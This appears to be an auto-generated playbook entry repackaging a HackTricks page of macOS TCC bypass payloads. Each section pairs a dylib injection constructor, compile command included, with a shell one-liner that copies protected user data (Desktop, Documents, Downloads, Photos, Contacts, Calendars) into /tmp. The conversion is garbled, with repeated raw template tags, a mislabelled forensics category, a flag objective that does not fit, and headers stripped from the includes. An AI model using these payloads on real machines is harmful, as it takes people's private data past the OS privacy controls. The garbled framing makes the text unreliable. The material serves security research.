# macOS TCC Payloads

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7F19388E6A0AFEF9`
> Repository: shishirsub10/hacktricks
> Original path: macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-tcc/macos-tcc-payloads.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-tcc/macos-tcc-payloads.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

Entitlement: None TCC: kTCCServiceSystemPolicyDesktopFolder {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Desktop to /tmp/desktop. {% tab title="Shell" %} Copy $HOME/Desktop to /tmp/desktop. {% endtabs %}

## Concept

Entitlement: None TCC: kTCCServiceSystemPolicyDesktopFolder {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Desktop to /tmp/desktop. {% tab title="Shell" %} Copy $HOME/Desktop to /tmp/desktop. {% endtabs %}

## Objective

Reproduce the documented solution for macOS TCC Payloads and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Desktop
- Desktop (command 2)
- Documents
- Documents (command 2)

## Tools

file

## Phases

### analysis: Desktop

Entitlement: None TCC: kTCCServiceSystemPolicyDesktopFolder {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Desktop to /tmp/desktop. {% tab title="Shell" %} Copy $HOME/Desktop to /tmp/desktop. {% endtabs %}

```objectivec
#include 
#include 
#include 
#include 
#import 

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{  
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;    

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Desktop"];
    NSString *tmpPhotosPath = @"/tmp/desktop";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

### analysis: Desktop (command 2)

Entitlement: None TCC: kTCCServiceSystemPolicyDesktopFolder {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Desktop to /tmp/desktop. {% tab title="Shell" %} Copy $HOME/Desktop to /tmp/desktop. {% endtabs %}

```bash
cp -r "$HOME/Desktop" "/tmp/desktop"
```

### analysis: Documents

Entitlement: None TCC: kTCCServiceSystemPolicyDocumentsFolder {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Documents to /tmp/documents. {% tab title="Shell" %} Copy $HOME/Documents to /tmp/documents. {% endtabs %}

```objectivec
#include 
#include 
#include 
#include 
#import 

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{  
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;    

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    NSString *tmpPhotosPath = @"/tmp/documents";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

### analysis: Documents (command 2)

Entitlement: None TCC: kTCCServiceSystemPolicyDocumentsFolder {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Documents to /tmp/documents. {% tab title="Shell" %} Copy $HOME/Documents to /tmp/documents. {% endtabs %}

```bash
cp -r "$HOME/Documents" "/tmp/documents"
```

### analysis: Downloads

Entitlement: None TCC: kTCCServiceSystemPolicyDownloadsFolder {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Downloads to /tmp/downloads. {% tab title="Shell" %} Copy $HOME/Dowloads to /tmp/downloads. {% endtabs %}

```objectivec
#include 
#include 
#include 
#include 
#import 

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{  
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;    

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Downloads"];
    NSString *tmpPhotosPath = @"/tmp/downloads";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

### analysis: Downloads (command 2)

Entitlement: None TCC: kTCCServiceSystemPolicyDownloadsFolder {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Downloads to /tmp/downloads. {% tab title="Shell" %} Copy $HOME/Dowloads to /tmp/downloads. {% endtabs %}

```bash
cp -r "$HOME/Downloads" "/tmp/downloads"
```

### analysis: Photos Library

Entitlement: com.apple.security.personal-information.photos-library TCC: kTCCServicePhotos {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Pictures/Photos Library.photoslibrary to /tmp/photos. {% tab title="Shell" %} Copy $HOME/Pictures/Photos Library.photoslibrary to /tmp/photos. {% endtabs %}

```objectivec
#include 
#include 
#include 
#include 
#import 

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{  
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;    

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Pictures/Photos Library.photoslibrary"];
    NSString *tmpPhotosPath = @"/tmp/photos";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

### analysis: Photos Library (command 2)

Entitlement: com.apple.security.personal-information.photos-library TCC: kTCCServicePhotos {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Pictures/Photos Library.photoslibrary to /tmp/photos. {% tab title="Shell" %} Copy $HOME/Pictures/Photos Library.photoslibrary to /tmp/photos. {% endtabs %}

```bash
cp -r "$HOME/Pictures/Photos Library.photoslibrary" "/tmp/photos"
```

### analysis: Contacts

Entitlement: com.apple.security.personal-information.addressbook TCC: kTCCServiceAddressBook {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Library/Application Support/AddressBook to /tmp/contacts. {% tab title="Shell" %} Copy $HOME/Library/Application Support/AddressBook to /tmp/contacts. {% endtabs %}

```objectivec
#include 
#include 
#include 
#include 
#import 

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{  
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;    

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Application Support/AddressBook"];
    NSString *tmpPhotosPath = @"/tmp/contacts";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

### analysis: Contacts (command 2)

Entitlement: com.apple.security.personal-information.addressbook TCC: kTCCServiceAddressBook {% tabs %} {% tab title="ObjetiveC" %} Copy $HOME/Library/Application Support/AddressBook to /tmp/contacts. {% tab title="Shell" %} Copy $HOME/Library/Application Support/AddressBook to /tmp/contacts. {% endtabs %}

```bash
cp -r "$HOME/Library/Application Support/AddressBook" "/tmp/contacts"
```

### analysis: Calendar

Entitlement: com.apple.security.personal-information.calendars TCC: kTCCServiceCalendar {% tabs %} {% tab title="ObjectiveC" %} Copy $HOME/Library/Calendars to /tmp/calendars. {% tab title="Shell" %} Copy $HOME/Library/Calendars to /tmp/calendars. {% endtabs %}

```objectivec
#include 
#include 
#include 
#include 
#import 

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{  
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;    

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Calendars/"];
    NSString *tmpPhotosPath = @"/tmp/calendars";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

### analysis: Calendar (command 2)

Entitlement: com.apple.security.personal-information.calendars TCC: kTCCServiceCalendar {% tabs %} {% tab title="ObjectiveC" %} Copy $HOME/Library/Calendars to /tmp/calendars. {% tab title="Shell" %} Copy $HOME/Library/Calendars to /tmp/calendars. {% endtabs %}

```bash
cp -r "$HOME/Library/Calendars" "/tmp/calendars"
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-tcc/macos-tcc-payloads.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-security-protections/macos-tcc/macos-tcc-payloads.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
